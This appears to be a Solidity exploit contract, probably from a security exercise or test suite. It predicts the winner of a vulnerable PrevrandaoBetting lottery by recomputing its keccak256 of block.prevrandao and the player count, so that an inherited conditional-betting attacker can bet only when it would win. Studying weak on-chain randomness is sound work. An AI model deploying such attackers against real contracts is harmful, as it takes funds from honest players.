// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {PrevrandaoBetting} from "./PrevrandaoBetting.sol";
import {ConditionalBettingAttacker} from "./ConditionalBettingAttacker.sol";

contract PrevrandaoAttacker is ConditionalBettingAttacker {
    constructor(PrevrandaoBetting target_) ConditionalBettingAttacker(target_) {}

    function predictedWinner() public view override returns (address) {
        address[] memory players = target.getPlayers();
        uint256 randomness = uint256(keccak256(abi.encodePacked(block.prevrandao, players.length)));
        return players[randomness % players.length];
    }
}
